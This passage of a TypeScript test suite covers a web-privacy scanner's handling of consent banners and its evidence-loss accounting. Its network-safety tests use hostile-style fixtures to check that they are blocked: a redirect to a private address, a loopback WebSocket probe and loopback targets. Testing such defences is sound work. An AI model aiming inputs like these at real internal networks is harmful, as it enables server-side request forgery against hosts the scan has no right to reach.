  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://www.consent-origin.com/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.equal(result.summary.firstPartyDomain, "www.consent-origin.com");
    assert.equal(new URL(result.conditions.finalUrl).origin, "http://www.consent-origin.com");
    assert.equal(result.summary.pageTitle, "", "page-authored titles are withheld by redaction policy");
    assert.equal(result.screenshot, null);
    assert.equal(result.requests.some((request) => request.domain === "account.consent-origin.com"), false);
    assert.equal(result.cookies.some((cookie) => cookie.name === "sibling-origin-cookie"), false);
    assert.equal(result.storage.some((entry) => entry.key === "sibling-origin-state"), false);
    assert.equal(siblingReceivedSyntheticInput, false);
    assert.equal(
      result.warnings.includes(
        "The consent interaction left the recorded site; later page state was not used and the active input probe was skipped."
      ),
      true
    );

    assert.deepEqual(
      staged!.measurement.phases.map((phase) => phase.kind),
      ["passive-load", "consent-interaction"]
    );
    assert.deepEqual(staged!.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "partial",
      reason: "load-failed",
      phaseId: 1
    });
    assert.deepEqual(staged!.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "skipped",
      reason: "load-failed"
    });
    // A detector that never ran must censor its evidence family, exactly as a
    // failed CNAME probe does. Recording only the detector status left run
    // quality "complete" over the two loudest absence claims in the product:
    // no synthetic input left this page, and no policy contradiction found.
    for (const detail of ["keystroke-probe", "policy-visit"] as const) {
      assert.ok(
        staged!.measurement.qualityFacts.captureLoss.some(
          (loss) => loss.family === "detector-output" && loss.kind === "dropped" && loss.detail === detail
        ),
        `${detail} did not censor detector-output evidence`
      );
    }
    for (const family of ["requests", "cookies", "storage", "fingerprinting", "consent-verification"] as const) {
      assert.equal(
        staged!.measurement.qualityFacts.captureLoss.some(
          (loss) => loss.family === family && loss.phaseId === 1 && loss.kind === "dropped"
        ),
        true,
        `missing ${family} subject-loss accounting`
      );
    }
    assert.ok(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" &&
          loss.phaseId === 1 &&
          loss.kind === "dropped" &&
          loss.detail === "consent-banner"
      ),
      "missing consent detector-output subject-loss accounting"
    );
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a consent control that reloads the page is not reported as a missing control", { timeout: 30_000 }, async () => {
  // The subject URL never changes, so subject-loss detection cannot see this.
  // The click lands, the reload destroys the context carrying its result, and
  // the retry then searches a page whose banner is already gone.
  const upstream = createServer((request, response) => {
    const consented = (request.headers.cookie ?? "").includes("cmp-choice=granted");
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Reloading CMP fixture</title>
      ${
        consented
          ? "<p>Thanks</p>"
          : `<div id="onetrust-banner-sdk">
               <button id="onetrust-accept-btn-handler" onclick="document.cookie='cmp-choice=granted; path=/'; location.reload();">Accept all</button>
             </div>`
      }`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://reloading-cmp.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const consentWarnings = result.warnings.filter((warning) => warning.startsWith("This visit was asked to choose"));
    assert.deepEqual(consentWarnings, redactScannerWarnings(consentWarnings, new RedactionPass()));
    assert.equal(consentWarnings.length, 1, consentWarnings.join(" | "));
    assert.doesNotMatch(consentWarnings[0], /no recognizable control was found/);
    assert.match(consentWarnings[0], /moved out from under the search/);
    // r2 ends the detector partial here and withholds the consent-banner
    // claim; the failure sentence is v1's record of that.
    assert.equal(v1ResultDisplayFacts(result).claims["consent-banner"].allowed, false);
    assert.equal(staged!.measurement.detectors["consent-banner"].status, "partial");
    assert.equal(staged!.measurement.detectors["consent-banner"].reason, "load-failed");
    assert.ok(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.family === "detector-output" && loss.detail === "consent-banner"
      )
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a consent control that never responds is disclosed as a click, not an empty search", { timeout: 30_000 }, async () => {
  // The anti-decoy rule is why this is not recorded as a click. It is also not
  // an empty search: a click landed, so the visit's evidence can span both
  // sides of a choice and "results reflect the pre-consent state" would be
  // false about a page this visit demonstrably clicked.
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Unresponsive CMP fixture</title>
      <div id="onetrust-banner-sdk">
        <button id="onetrust-accept-btn-handler">Accept all</button>
      </div>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://unresponsive-cmp.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.equal(result.consentInteraction?.clicked, false);
    const consentWarnings = result.warnings.filter((warning) => warning.startsWith("This visit was asked to choose"));
    assert.deepEqual(consentWarnings, redactScannerWarnings(consentWarnings, new RedactionPass()));
    assert.equal(consentWarnings.length, 1, consentWarnings.join(" | "));
    assert.match(consentWarnings[0], /clicked a control that never visibly responded/);
    assert.doesNotMatch(consentWarnings[0], /no recognizable control was found/);
    assert.equal(v1ResultDisplayFacts(result).claims["consent-banner"].allowed, false);
    assert.deepEqual(staged!.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "partial",
      reason: "scan-failed",
      phaseId: 1
    });
    assert.ok(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" &&
          loss.phaseId === 1 &&
          loss.kind === "dropped" &&
          loss.detail === "consent-banner"
      )
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("an unrelated detached subframe is disclosed as lost coverage, not a page that moved", { timeout: 60_000 }, async () => {
  // An unreadable frame has two causes that look identical from outside: a
  // consent control that reloads the page on click (the page really did move
  // out from under the search) and an unrelated subframe detaching mid-probe
  // (it did not). Attributing the second to the first published a false
  // statement about the site, made from a failure of the instrument, for any
  // page with detachable embedded frames.
  //
  // The fixture contains one empty, control-free subframe. A test-only scanner
  // hook removes it immediately before the real consent evaluation, so the
  // evaluation itself deterministically observes a detached frame while the
  // top document stays put and no control can have been dispatched.
  let detachedSubframes = 0;
  let detachedSubframeObserved = false;
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Detaching subframe fixture</title>
      <p>No consent control in the top document.</p>
      <iframe title="Unrelated embedded content"></iframe>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result } = await scanSiteWithMeasurement(
      {
        url: "http://detaching-subframe.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        beforeConsentSubframeEvaluationForTests: async (frame) => {
          assert.notEqual(frame.parentFrame(), null);
          const frameElement = await frame.frameElement();
          try {
            await frameElement.evaluate((element) => element.parentNode?.removeChild(element));
            detachedSubframes += 1;
            detachedSubframeObserved = frame.isDetached();
          } finally {
            await frameElement.dispose();
          }
        }
      }
    );

    assert.equal(detachedSubframes, 1);
    assert.equal(detachedSubframeObserved, true);
    assert.equal(result.consentInteraction?.clicked, false);
    const consentWarnings = result.warnings.filter((warning) => warning.startsWith("This visit was asked to choose"));
    assert.deepEqual(consentWarnings, redactScannerWarnings(consentWarnings, new RedactionPass()));
    assert.equal(consentWarnings.length, 1, consentWarnings.join(" | "));
    // The probe lost at least one frame, so it must disclose incomplete
    // coverage; the top document never navigated, so it may not say otherwise.
    assert.match(consentWarnings[0], /one or more frames could not be read/);
    assert.match(consentWarnings[0], /was clicked is unknown/);
    assert.doesNotMatch(consentWarnings[0], /moved out from under the search/);
    assert.doesNotMatch(consentWarnings[0], /no recognizable control was found/);
    assert.equal(v1ResultDisplayFacts(result).claims["consent-banner"].allowed, false);
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a consent search that threw or read no frame after its phase began publishes a partial consent detector", { timeout: 60_000 }, async () => {
  // Once the consent-interaction phase begins, the consent facts claim an
  // attempt and the phase carries the after-interaction reads. A detector
  // recorded failed beside that attempt is a report the r2 consent evaluator
  // refuses, so the whole public scan failed instead of publishing. The v1
  // consent line still names what actually happened to the search.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      host === "www.consent-search-threw.com"
        ? `<!doctype html><title>Consent search fixture</title>
            <p>No consent control in the top document.</p>
            <iframe title="Embedded content"></iframe>`
        : `<!doctype html><title>Consent search fixture</title>
            <p>No consent control in the top document.</p>`
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  const baseOptions = {
    publicUrlAlreadyVerified: true,
    verifyPublicUrl: async () => undefined,
    resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 as const }],
    connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
    resolveCnameChain: async () => []
  };

  try {
    let subframeHookThrows = 0;
    let consentSearchRejections = 0;
    const cases = [
      {
        // A throwing hook sits outside the per-frame catch, so the whole
        // search rejects: applyConsentChoice's caller records scan-failed.
        failure: "scan-failed" as const,
        url: "http://www.consent-search-threw.com/",
        options: {
          ...baseOptions,
          beforeConsentSubframeEvaluationForTests: async () => {
            subframeHookThrows += 1;
            throw new Error("synthetic consent search failure");
          }
        }
      },
      {
        // Every consent evaluation of the only frame rejects: zero readable
        // frames and no other failure, which the scanner names engine-unavailable.
        failure: "engine-unavailable" as const,
        url: "http://www.consent-search-unread.com/",
        options: {
          ...baseOptions,
          beforePassiveShieldsBoundaryForTests: async (page: Page) => {
            const frame = page.mainFrame();
            const evaluate = frame.evaluate.bind(frame) as (fn: unknown, arg?: unknown) => Promise<unknown>;
            Object.defineProperty(frame, "evaluate", {
              configurable: true,
              writable: true,
              value: (fn: unknown, arg?: unknown) => {
                if (fn !== findAndClickConsentControl) return evaluate(fn, arg);
                consentSearchRejections += 1;
                return Promise.reject(new Error("Execution context was destroyed, most likely because of a navigation"));
              }
            });
          }
        }
      }
    ];

    for (const { failure, url, options } of cases) {
      const visit = await scanSiteWithMeasurement(
        { url, device: "desktop", gpcEnabled: false, consentMode: "accept-all" },
        options
      );
      const { result, measurement: staged } = visit;
      const consentPhase = staged.measurement.phases.find((phase) => phase.kind === "consent-interaction");
      assert.ok(consentPhase, `${failure}: the consent phase must begin`);
      assert.equal(staged.consent?.interactionAttempted, true, failure);
      assert.equal(staged.consent?.controlActivated, false, failure);
      assert.deepEqual(
        staged.measurement.detectors["consent-banner"],
        {
          version: DETECTOR_VERSIONS["consent-banner"],
          status: "partial",
          reason: "scan-failed",
          phaseId: consentPhase.phaseId
        },
        failure
      );
      assert.deepEqual(
        staged.measurement.qualityFacts.captureLoss
          .filter((loss) => loss.detail === "consent-banner" || loss.detail === "consent-verification")
          .map((loss) => [loss.family, loss.phaseId, loss.kind]),
        [
          ["detector-output", consentPhase.phaseId, "dropped"],
          ["consent-verification", consentPhase.phaseId, "dropped"]
        ],
        failure
      );
      // The v1 line is the one the failure names, byte for byte.
      assert.deepEqual(
        result.warnings.filter((warning) => warning.startsWith("This visit was asked to choose")),
        [consentInteractionWarning({ mode: "accept-all", clicked: false }, failure)],
        failure
      );
      // The visit publishes.
      const report = toPublicScanReportR2(
        buildRuntimeScanReportV2R2(visit, "public-api", {
          SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
        } as NodeJS.ProcessEnv)
      );
      assert.equal(report.run.detectors["consent-banner"].status, "partial", failure);
      assert.equal(report.run.evidence.consent?.interactionAttempted, true, failure);
      // v1 has no detector ledger; the failure sentence withholds the claim.
      const { r2, v1 } = bothWireDisplayFacts(visit);
      assert.equal(r2.claims["consent-banner"].allowed, false, failure);
      assert.equal(v1.claims["consent-banner"].allowed, false, failure);
      assertV1WithholdsEachClaimR2Withholds(r2, v1);
    }
    assert.equal(subframeHookThrows, 1, "the throwing hook must be what ended the first search");
    assert.ok(consentSearchRejections > 0, "the second search must have been refused every frame read");
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("post-consent cross-site reload evidence is rejected and the active input probe is skipped", { timeout: 30_000 }, async () => {
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("other-subject.test")) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Other subject</title><input type='text'>");
      return;
    }

    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Consent redirect fixture</title>
      <script>
        const rejected = localStorage.getItem("cmp-choice") === "rejected";
        const tcData = {
          gdprApplies: true,
          eventStatus: rejected ? "tcloaded" : "cmpuishown",
          purpose: { consents: rejected ? { "1": false } : {} }
        };
        window.__tcfapi = (command, version, callback) => callback(tcData, true);
        window.reject = () => {
          localStorage.setItem("cmp-choice", "rejected");
          tcData.eventStatus = "useractioncomplete";
          tcData.purpose = { consents: { "1": false } };
          document.getElementById("consent-banner").style.display = "none";
        };
        if (rejected) location.replace("http://other-subject.test/");
      </script>
      <div id="consent-banner"><button onclick="reject()">Reject all</button></div>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://consent-origin.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "reject-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.equal(
      result.warnings.includes(
        "The post-consent reload left the recorded site; its state was not used and the active input probe was skipped."
      ),
      true
    );
    assert.deepEqual(
      staged!.measurement.phases.map((phase) => phase.kind),
      ["passive-load", "consent-interaction", "post-choice-reload"]
    );
    const reloadPhase = staged!.measurement.phases.find((phase) => phase.kind === "post-choice-reload")!;
    assert.deepEqual(staged!.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "skipped",
      reason: "load-failed"
    });
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "consent-verification" &&
          loss.phaseId === reloadPhase.phaseId &&
          loss.kind === "dropped"
      ),
      true
    );
    assert.equal(
      staged!.consent?.verificationObservations.some((observation) => observation.phaseId === reloadPhase.phaseId),
      false
    );
    assert.equal(
      staged!.consent?.bannerTransition?.observations.some((observation) => observation.phaseId === reloadPhase.phaseId),
      false
    );
    // The reload's dropped consent-verification loss withholds the
    // consent-banner claim on r2; the reload's line withholds it on v1.
    const v1 = v1ResultDisplayFacts(result);
    assert.equal(v1.claims["consent-banner"].allowed, false);
    assert.equal(v1.claims["keystroke-exfiltration"].allowed, false);
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite blocks a browser request when the connect-time resolver returns a private address", { timeout: 20_000 }, async () => {
  try {
    await assert.rejects(
      () =>
        scanSite(
          {
            url: "http://rebind.test/",
            device: "desktop",
            gpcEnabled: false,
            consentMode: "observe"
          },
          {
            publicUrlAlreadyVerified: true,
            verifyPublicUrl: async () => undefined,
            resolvePublicHost: async () => [{ address: "127.0.0.1", family: 4 }]
          }
        ),
      (error) => error instanceof PublicScanError && /local or private network address/.test(error.message)
    );
  } finally {
    await closeSharedBrowserForTests();
  }
});

test("scanSite reports a DNS-failed target as an honest load failure, never a private-address block", { timeout: 20_000 }, async () => {
  // The connect-time resolver says the name has no address: the site's own
  // answer, so the failure declares page-load-failed. A resolver failure
  // proves nothing about the site and stays cause-less, worded so it blames
  // neither side.
  const dnsError = (code: string) => Object.assign(new Error(`getaddrinfo ${code} gone.test`), { code });
  const scanGone = (resolverError: Error) =>
    scanSite(
      {
        url: "http://gone.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => {
          throw resolverError;
        }
      }
    );
  try {
    await assert.rejects(
      () => scanGone(dnsError("ENOTFOUND")),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 502 &&
        error.failureCause === "page-load-failed" &&
        /down, unreachable, or blocking automated visits/.test(error.message) &&
        !/local or private network address/.test(error.message)
    );
    for (const resolverError of [dnsError("EAI_AGAIN"), new Error("getaddrinfo ENOTFOUND gone.test")]) {
      await assert.rejects(
        () => scanGone(resolverError),
        (error) =>
          error instanceof PublicScanError &&
          error.status === 502 &&
          error.failureCause === undefined &&
          /could not tell whether the site or its own network path failed/.test(error.message) &&
          !/local or private network address/.test(error.message)
      );
    }
  } finally {
    await closeSharedBrowserForTests();
  }
});

test("scanSite declares a page address answered with a file to download as the site's answer", { timeout: 60_000 }, async () => {
  // Headless Chromium downloads an attachment and a PDF instead of rendering
  // them, and Playwright rejects the navigation with no network error. The
  // site is up and gives the same answer every time, so the scan declares
  // page-is-download with no retry advice, never the cause-less failure
  // that told the visitor to try again shortly.
  const upstream = createServer((request, response) => {
    if (request.url === "/attachment") {
      response.writeHead(200, { "content-type": "text/html", "content-disposition": "attachment; filename=page.html" });
      response.end("<!doctype html><title>Saved</title><p>saved");
    } else if (request.url === "/policy.pdf") {
      response.writeHead(200, { "content-type": "application/pdf" });
      response.end("%PDF-1.4\n%%EOF\n");
    } else if (request.url === "/policy") {
      response.writeHead(302, { location: "/policy.pdf" });
      response.end();
    } else {
      response.writeHead(404);
      response.end();
    }
  });
  await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", () => resolve()));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    for (const pathname of ["/attachment", "/policy.pdf", "/policy"]) {
      await assert.rejects(
        () =>
          scanSite(
            { url: `http://files.test${pathname}`, device: "desktop", gpcEnabled: false, consentMode: "observe" },
            {
              publicUrlAlreadyVerified: true,
              verifyPublicUrl: async () => undefined,
              resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
              connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
              resolveCnameChain: async () => []
            }
          ),
        (error) =>
          error instanceof PublicScanError &&
          error.status === 422 &&
          error.failureCause === "page-is-download" &&
          error.message === PAGE_IS_DOWNLOAD_MESSAGE,
        pathname
      );
    }
    assert.doesNotMatch(PAGE_IS_DOWNLOAD_MESSAGE, /try again|shortly|\bdown\b|refus|block/i);
  } finally {
    await closeSharedBrowserForTests();
    upstream.closeAllConnections();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite ends a navigation the route guard refused for its host with the gate's own answer", { timeout: 90_000 }, async () => {
  // Production verifies the target at the gate, then the page route re-runs
  // the public-host check on the navigation request. A second lookup that
  // disagrees with the first (a private address in a round-robin answer, no
  // address, a lookup past its deadline, too many addresses) is the gate's
  // own subject refusal, never the cause-less failure the scanner's own
  // aborts give. Every other guard refusal stays the scanner's.
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html" });
    response.end("<!doctype html><title>Never reached</title>");
  });
  await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", () => resolve()));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const scanRefusedBy = (refusal: Error) =>
    scanSite(
      { url: "http://flaky-dns.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => {
          throw refusal;
        },
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
  try {
    for (const refusal of [
      new PublicScanError("Local and private network targets are blocked.", 400, "private-target"),
      new PublicScanError("The host could not be resolved to a public address.", 400, "target-unreachable"),
      new PublicUrlDnsTimeoutError(5_000),
      new PublicScanError("The host resolved to more than 64 addresses, which this scanner will not verify.", 400, "address-fanout-target")
    ]) {
      await assert.rejects(() => scanRefusedBy(refusal), (error) => error === refusal, String(refusal.failureCause));
    }
    for (const refusal of [new PublicUrlDnsUnavailableError("EAI_AGAIN"), new Error("resolver exploded")]) {
      await assert.rejects(
        () => scanRefusedBy(refusal),
        (error) =>
          error instanceof PublicScanError &&
          error.status === 502 &&
          error.failureCause === undefined &&
          error.message === UNATTRIBUTED_NAVIGATION_FAILURE_MESSAGE,
        refusal.message
      );
    }
  } finally {
    await closeSharedBrowserForTests();
    upstream.closeAllConnections();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite never blames the site for an upstream socket error its own host raised", { timeout: 60_000 }, async () => {
  // The scan proxy records "upstream-failed" for the site's connection
  // failures and "local-upstream-failure" for an errno raised on the
  // scanner's own host (out of descriptors here), which says nothing about
  // the site, so only the first declares page-load-failed.
  // An upstream that accepts and never answers, so the only thing that ends
  // the request is the socket error the test raises on it.
  const accepted = new Set<Socket>();
  const upstream = createNetServer((socket) => {
    accepted.add(socket);
    socket.on("error", () => undefined);
    socket.once("close", () => accepted.delete(socket));
  });
  await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", () => resolve()));
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const failingSocket = (code: string): Socket => {
    const socket = connect(address.port, "127.0.0.1");
    socket.once("connect", () => {
      setTimeout(() => socket.destroy(Object.assign(new Error(`read ${code}`), { code })), 50);
    });
    return socket;
  };
  const scanFailingWith = (code: string) =>
    scanSite(
      { url: "http://errno.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => failingSocket(code),
        resolveCnameChain: async () => []
      }
    );
  try {
    await assert.rejects(
      () => scanFailingWith("ECONNREFUSED"),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 502 &&
        error.failureCause === "page-load-failed" &&
        error.message === PAGE_LOAD_FAILED_MESSAGE
    );
    await assert.rejects(
      () => scanFailingWith("EMFILE"),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 502 &&
        error.failureCause === undefined &&
        error.message === UNATTRIBUTED_NAVIGATION_FAILURE_MESSAGE
    );
  } finally {
    await closeSharedBrowserForTests();
    for (const socket of accepted) socket.destroy();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite forces loopback literals through the connect-time proxy", { timeout: 20_000 }, async () => {
  try {
    await assert.rejects(
      () =>
        scanSite(
          {
            url: "http://127.0.0.1/",
            device: "desktop",
            gpcEnabled: false,
            consentMode: "observe"
          },
          {
            publicUrlAlreadyVerified: true,
            verifyPublicUrl: async () => undefined
          }
        ),
      (error) => error instanceof PublicScanError && /local or private network address/.test(error.message)
    );
  } finally {
    await closeSharedBrowserForTests();
  }
});

test("scanSite blames a private target reached through a main-frame redirect hop", { timeout: 20_000 }, async () => {
  // Route handlers never see redirect hops, so the hop reaches the
  // connect-time proxy directly; the failure classification must still count
  // it as part of the navigation.
  const upstream = createServer((_request, response) => {
    response.writeHead(302, { location: "http://10.1.2.3/" });
    response.end();
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    await assert.rejects(
      () =>
        scanSite(
          { url: "http://hop.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
          {
            publicUrlAlreadyVerified: true,
            verifyPublicUrl: async () => undefined,
            resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
            connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
            resolveCnameChain: async () => []
          }
        ),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 400 &&
        error.failureCause === "private-target"
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a public page that stalls after a loopback WebSocket probe is a load timeout, not a private target", { timeout: 60_000 }, async () => {
  // Playwright routing cannot see WebSockets, so the probe reaches the
  // connect-time proxy and is refused there as non-public-address. That block
  // is correct and says nothing about the page, which was served from a
  // public address and then never reached domcontentloaded. This takes the
  // full navigation timeout by construction.
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.write(
      '<!doctype html><title>Stall</title><script>try{new WebSocket("ws://127.0.0.1:45678/")}catch(e){}</script><p>loading'
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  try {
    await assert.rejects(
      () =>
        scanSite(
          { url: "http://stall.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
          {
            publicUrlAlreadyVerified: true,
            verifyPublicUrl: async () => undefined,
            resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
            connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
            resolveCnameChain: async () => []
          }
        ),
      (error) =>
        error instanceof PublicScanError &&
        error.status === 504 &&
        error.failureCause === "page-load-timeout" &&
        !/local or private network address/.test(error.message)
    );
  } finally {
    await closeSharedBrowserForTests();
    upstream.closeAllConnections();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a scan budget that runs out in the scanner's own setup is the scanner's, never a page-load timeout", () => {
  const started = 1_000_000;
  // The same budget, read in setup and after the page has its window.
  assert.equal(setupScanTimeout(started, 30_000, started + 1_000), 30_000);
  assert.equal(setupScanTimeout(started, 30_000, started + 20_000), 25_000);
  assert.throws(
    () => setupScanTimeout(started, 30_000, started + 45_000),
    (error) =>
      error instanceof PublicScanError &&
      error.status === 503 &&
      error.failureCause === "service-error" &&
      error.message === SCAN_SETUP_TIMEOUT_MESSAGE
  );
  assert.throws(
    () => scanTimeout(started, 30_000, started + 45_000),
    (error) => error instanceof PublicScanError && error.status === 504 && error.failureCause === "page-load-timeout"
  );
  // A navigation timeout is the site's only inside the full window.
  const full = navigationTimeoutError(30_000);
  assert.equal(full.status, 504);
  assert.equal(full.failureCause, "page-load-timeout");
  const cut = navigationTimeoutError(29_999);
  assert.equal(cut.status, 503);
  assert.equal(cut.failureCause, "service-error");
  assert.equal(cut.message, NAVIGATION_WINDOW_CUT_MESSAGE);
  // The featured-scan retry still recognizes both as the scan deadline.
  assert.match(SCAN_SETUP_TIMEOUT_MESSAGE, /scan exceeded the maximum scan duration/);
  assert.match(NAVIGATION_WINDOW_CUT_MESSAGE, /scan exceeded the maximum scan duration/);
});

test("scanSite declares a scanner-side cause when the budget is gone before the page is requested", { timeout: 30_000 }, async () => {
  // The whole budget is spent before setup begins, so the first setup step
  // (the shared browser) already finds it exhausted. Before, that was the
  // site's page-load-timeout.
  try {
    await assert.rejects(
      () =>
